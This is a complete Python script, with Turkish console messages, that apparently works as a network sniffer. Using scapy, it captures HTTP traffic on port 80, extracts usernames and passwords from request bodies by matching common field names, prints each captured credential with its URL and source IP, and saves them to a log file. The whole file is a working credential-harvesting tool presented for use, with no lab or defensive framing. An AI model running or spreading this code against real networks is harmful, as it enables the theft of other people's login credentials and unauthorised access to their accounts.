from scapy.all import sniff, Raw
from scapy.layers import http
from urllib.parse import parse_qs
import threading
from datetime import datetime


class HTTPSniffer:
    def __init__(self, debug=False):
        self.stop_event = threading.Event()
        self.sniff_thread = None
        self.captured_data = []
        self.debug = debug
        self.packet_count = 0
        self.http_count = 0

    def get_url(self, packet):
        host = packet[http.HTTPRequest].Host.decode(errors='ignore')
        path = packet[http.HTTPRequest].Path.decode(errors='ignore')
        return host + path

    USERNAME_KEYS = {"username", "user", "login", "email", "uname"}
    PASSWORD_KEYS = {"password", "pass", "pwd", "passwd"}

    def get_login_info(self, packet):
        if not packet.haslayer(Raw):
            return None
        load = packet[Raw].load.decode(errors='ignore')
        all_keys = self.USERNAME_KEYS | self.PASSWORD_KEYS
        if not any(k in load.lower() for k in all_keys):
            return None
        fields = parse_qs(load)
        username = next((fields[k][0] for k in fields if k.lower() in self.USERNAME_KEYS), None)
        password = next((fields[k][0] for k in fields if k.lower() in self.PASSWORD_KEYS), None)
        if username or password:
            return {'username': username, 'password': password}
        return None

    def packet_callback(self, packet):
        self.packet_count += 1

        if not packet.haslayer(http.HTTPRequest):
            return

        self.http_count += 1
        url = self.get_url(packet)

        if self.debug:
            print(f"[DEBUG] HTTP İsteği >> {url}")

        login_info = self.get_login_info(packet)
        if login_info:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

            print("\n" + "=" * 60)
            print(f"[!] CREDENTIAL YAKALANDI! [{timestamp}]")
            print("=" * 60)
            print(f"[+] URL           : {url}")
            if login_info['username']:
                print(f"[+] Kullanıcı Adı : {login_info['username']}")
            if login_info['password']:
                print(f"[+] Şifre         : {login_info['password']}")
            if packet.haslayer('IP'):
                print(f"[+] Kaynak IP     : {packet['IP'].src}")
            print("=" * 60 + "\n")

            with open("captured_logs.txt", "a") as f:
                f.write(f"\n[{timestamp}]\n")
                f.write(f"URL: {url}\n")
                if login_info['username']:
                    f.write(f"Kullanıcı Adı: {login_info['username']}\n")
                if login_info['password']:
                    f.write(f"Şifre: {login_info['password']}\n")
                f.write("-" * 40 + "\n")

            self.captured_data.append({
                'timestamp': timestamp,
                'url': url,
                'username': login_info['username'],
                'password': login_info['password']
            })

    def start(self, iface=None):
        self.stop_event.clear()
        self.packet_count = 0
        self.http_count = 0

        def sniff_loop():
            print("\n[+] HTTP Sniffer başlatıldı!")
            if iface:
                print(f"[+] Interface: {iface} — HTTP dinleniyor...")
            else:
                print("[+] HTTP dinleniyor (varsayılan interface)...")
            print("[+] Kullanıcı adı ve şifre bekleniyor...")
            print()

            sniff(
                filter="tcp port 80",
                iface=iface,
                store=False,
                prn=self.packet_callback,
                stop_filter=lambda x: self.stop_event.is_set()
            )

        self.sniff_thread = threading.Thread(target=sniff_loop, daemon=True)
        self.sniff_thread.start()
        return True

    def stop(self):
        print("\n[+] Sniffer durduruluyor...")
        print(f"[DEBUG] Toplam paket: {self.packet_count}")
        print(f"[DEBUG] HTTP paketi: {self.http_count}")
        self.stop_event.set()
        if self.sniff_thread and self.sniff_thread.is_alive():
            self.sniff_thread.join(timeout=2)
        print(f"[+] Toplam yakalanan credential: {len(self.captured_data)}")

    def get_captured_data(self):
        return self.captured_data


if __name__ == "__main__":
    import time
    s = HTTPSniffer(debug=True)
    try:
        s.start()
        print("[!] Durdurmak için CTRL+C")
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        s.stop()
